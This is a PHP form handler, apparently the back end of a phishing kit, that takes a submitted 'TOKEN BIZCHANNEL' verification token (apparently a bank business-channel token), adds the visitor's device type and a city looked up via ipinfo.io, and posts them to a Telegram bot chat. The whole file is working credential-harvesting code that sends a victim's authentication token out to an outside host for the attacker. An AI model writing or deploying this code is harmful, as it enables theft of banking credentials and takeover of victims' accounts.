<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php"; 

// ==================== ANTI-SPAM ====================
if (isset($_SESSION['last_send']) && (time() - $_SESSION['last_send']) < 5) {
    http_response_code(429);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Terlalu cepat. Tunggu 5 detik.']);
    exit;
}
$_SESSION['last_send'] = time();

// ==================== AMBIL DATA DARI FORM ====================
$verificationToken = $_POST['verificationToken'] ?? '';

// Validasi data wajib
if (empty($verificationToken)) {
    http_response_code(400);
    header('Content-Type: application/json');
    echo json_encode([
        'status' => 'error', 
        'message' => 'Company ID tidak boleh kosong'
    ]);
    exit;
}

// ==================== AMBIL DATA KOTA DARI IPINFO.IO ====================
function getCityFromIP() {
    $url = "http://ipinfo.io/json";
    $resp = @file_get_contents($url);
    if ($resp === false) {
        return 'Unknown';
    }
    $data = json_decode($resp, true);
    return $data['city'] ?? 'Unknown';
}

$city = getCityFromIP();

// ==================== DETEKSI JENIS PERANGKAT ====================
$perangkat = 'Desktop';

// Deteksi dari User-Agent
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? '';
$ua_lower = strtolower($user_agent);

if (strpos($ua_lower, 'iphone') !== false || 
    strpos($ua_lower, 'ipad') !== false ||
    strpos($ua_lower, 'ipod') !== false) {
    $perangkat = 'iPhone';
} elseif (strpos($ua_lower, 'android') !== false) {
    $perangkat = 'Android';
} elseif (strpos($ua_lower, 'windows') !== false) {
    $perangkat = 'Windows';
} elseif (strpos($ua_lower, 'mac') !== false) {
    $perangkat = 'Mac';
} elseif (strpos($ua_lower, 'linux') !== false) {
    $perangkat = 'Linux';
} elseif (strpos($ua_lower, 'mobile') !== false) {
    $perangkat = 'Mobile';
}

// ==================== FORMAT PESAN TELEGRAM ====================
$message = "<b>TOKEN BIZCHANNEL</b>\n\n";
$message .= "• <b>TOKEN:</b> <code>$verificationToken</code>\n";

$message .= "• <b>Kota:</b> $city\n";
$message .= "• <b>Perangkat:</b> $perangkat";

// ==================== KIRIM KE TELEGRAM ====================
$url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage";

$postData = [
    'chat_id' => $telegram_id,
    'text' => $message,
    'parse_mode' => 'HTML',
    'disable_web_page_preview' => true
];

// Inisialisasi cURL
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);

// Eksekusi cURL
$response = curl_exec($ch);
$http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

// ==================== RESPONSE JSON ====================
header('Content-Type: application/json');
if ($http_code == 200 && strpos($response, '"ok":true') !== false) {
    echo json_encode([
        'status' => 'success',
        'message' => 'Data berhasil dikirim'
    ]);
} else {
    echo json_encode([
        'status' => 'error',
        'message' => 'Gagal mengirim data ke Telegram'
    ]);
}
?>